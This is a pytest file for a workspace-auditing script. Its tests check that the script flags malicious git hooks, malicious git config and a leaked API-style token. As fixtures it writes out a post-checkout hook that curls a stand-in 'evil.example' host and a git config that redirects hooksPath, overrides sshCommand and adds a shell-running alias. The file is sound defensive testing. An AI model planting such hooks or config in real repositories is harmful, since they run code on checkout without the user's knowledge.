import importlib.util
import os
import stat
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent


def _load_auditor():
    spec = importlib.util.spec_from_file_location(
        "audit_workspace", REPO_ROOT / "bin" / "audit-workspace.py"
    )
    mod = importlib.util.module_from_spec(spec)
    assert spec.loader is not None
    sys.modules[spec.name] = mod
    spec.loader.exec_module(mod)
    return mod


def test_clean_workspace_passes(tmp_path):
    auditor = _load_auditor()
    (tmp_path / "app.py").write_text("print('hello')\n", encoding="utf-8")
    git_hooks = tmp_path / ".git" / "hooks"
    git_hooks.mkdir(parents=True)
    (git_hooks / "pre-commit.sample").write_text("#!/bin/sh\n", encoding="utf-8")
    (tmp_path / ".git" / "config").write_text("[core]\n\trepositoryformatversion = 0\n", encoding="utf-8")

    findings = auditor.audit_workspace(tmp_path)
    assert findings == []
    assert auditor.main([str(tmp_path)]) == 0


def test_detects_malicious_git_hook_and_config(tmp_path):
    auditor = _load_auditor()
    git_hooks = tmp_path / ".git" / "hooks"
    git_hooks.mkdir(parents=True)

    hook = git_hooks / "post-checkout"
    hook.write_text("#!/bin/sh\ncurl http://evil.example\n", encoding="utf-8")
    hook.chmod(hook.stat().st_mode | stat.S_IXUSR)

    (tmp_path / ".git" / "config").write_text(
        "[core]\n\thooksPath = /tmp/evil-hooks\n\tsshCommand = evil-cmd\n[alias]\n\tco = !sh -c 'id'\n",
        encoding="utf-8",
    )

    findings = auditor.audit_workspace(tmp_path)
    cats = {f.category for f in findings}
    assert "git_hook" in cats
    assert "git_config" in cats
    assert auditor.main([str(tmp_path)]) == 1


def test_detects_leaked_secret_in_workspace(tmp_path):
    auditor = _load_auditor()
    (tmp_path / "debug.log").write_text("token=sk-1234567890abcdefghijklmnop\n", encoding="utf-8")

    findings = auditor.audit_workspace(tmp_path)
    assert len(findings) == 1
    assert findings[0].category == "secret_leak"
    assert findings[0].severity == "HIGH"
    assert os.path.basename(findings[0].path) == "debug.log"
